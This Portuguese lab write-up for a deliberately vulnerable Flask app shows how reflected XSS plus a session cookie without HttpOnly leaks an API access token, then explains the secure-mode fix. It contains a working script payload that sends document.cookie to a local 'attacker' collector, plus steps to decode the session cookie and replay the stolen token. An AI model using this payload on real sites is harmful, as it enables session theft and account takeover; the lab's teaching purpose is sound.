# Ataque 3 — Vazamento de token (XSS refletido + cookie sem `HttpOnly`)

**Onde mora a falha:** duas falhas combinadas no `client-app` modo `vulnerable`:
1. `/search?q=` reflete o parâmetro sem escapar (`Markup(q)` em `app.py`), um XSS refletido
   clássico.
2. O cookie de sessão guarda o `access_token` em texto legível e **sem `HttpOnly`**
   (`SESSION_COOKIE_HTTPONLY=False`), então um script injetado consegue lê-lo via
   `document.cookie`.

Isoladamente, cada uma seria menos grave: XSS sem token no cookie não vaza credencial de API;
`HttpOnly` desligado sem XSS não é explorável por um atacante remoto. Juntas, permitem o roubo
completo da sessão.

## A ideia do ataque

O atacante crafta uma URL para `/search` com um payload de JavaScript que lê `document.cookie`
e envia o conteúdo para o servidor do atacante (`attacker:6666/collect`). Se convencer a vítima
a clicar (phishing, link encurtado, etc.), o script roda no navegador dela, com a sessão dela
ativa, e exfiltra o cookie — que contém o `access_token` em claro.

## Reprodução

1. Ambiente no ar, modo vulnerável. Autentique como `alice` em `http://localhost:5000`.
2. Com a sessão ativa, acesse esta URL (ela simula o clique da vítima num link malicioso):

   ```
   http://localhost:5000/search?q=<script>fetch('http://localhost:6666/collect?data='+encodeURIComponent(document.cookie))</script>
   ```

3. Confirme no DevTools do navegador (*Network*) que uma requisição para
   `localhost:6666/collect` saiu com o cookie na query string.
4. Acesse `http://localhost:6666/`: o painel do atacante mostra o cookie capturado.
5. O cookie é assinado pelo Flask, mas **não cifrado** — qualquer um com a `FLASK_SECRET_KEY`
   consegue decodificá-lo (no laboratório, a chave está no `.env`, então isso é só uma
   formalidade; o ponto didático é que o valor nunca deveria estar no cliente). Decodifique com:

   ```bash
   python3 -c "
   from itsdangerous import URLSafeTimedSerializer
   from flask.sessions import TaggedJSONSerializer
   s = URLSafeTimedSerializer('troque-esta-chave', salt='cookie-session',
       serializer=TaggedJSONSerializer(), signer_kwargs={'key_derivation': 'hmac', 'digest_method': __import__('hashlib').sha1})
   print(s.loads('<cole o valor do cookie aqui>'))
   "
   ```

6. Pegue o `access_token` exibido e teste em `http://localhost:6666/replay?token=<token>`: o
   servidor do atacante consegue ler **e criar** notas em nome da vítima.

## Captura no Wireshark

Filtro `http.request.uri contains "/search"`: mostre a resposta do `client-app` contendo o
`<script>` refletido sem qualquer escape. Filtro `http contains "collect"`: mostre a
requisição saindo do navegador da vítima para o servidor do atacante com o cookie na URL.

## Correção (modo `secure`)

- `/search` deixa o Jinja escapar normalmente (autoescape padrão do Flask): o payload vira
  texto literal na tela (`&lt;script&gt;...`), nunca executa.
- `Content-Security-Policy: default-src 'self'` bloqueia scripts inline mesmo que algum outro
  ponto do app falhasse em escapar.
- O cookie de sessão do modo `secure` carrega só um identificador aleatório opaco (`sid`); o
  `access_token` fica em um dicionário **no servidor**, nunca no navegador. Mesmo um XSS bem-
  sucedido não teria o token para roubar.
- `SESSION_COOKIE_HTTPONLY=True` e `SESSION_COOKIE_SAMESITE=Lax` adicionam uma segunda camada,
  caso algum outro vetor tentasse ler ou reenviar o cookie.

Teste automatizado equivalente: `client-app/tests/test_client.py::SecureMode::test_xss_escapado_e_csp`
e `test_cookie_sem_token_e_com_flags`.
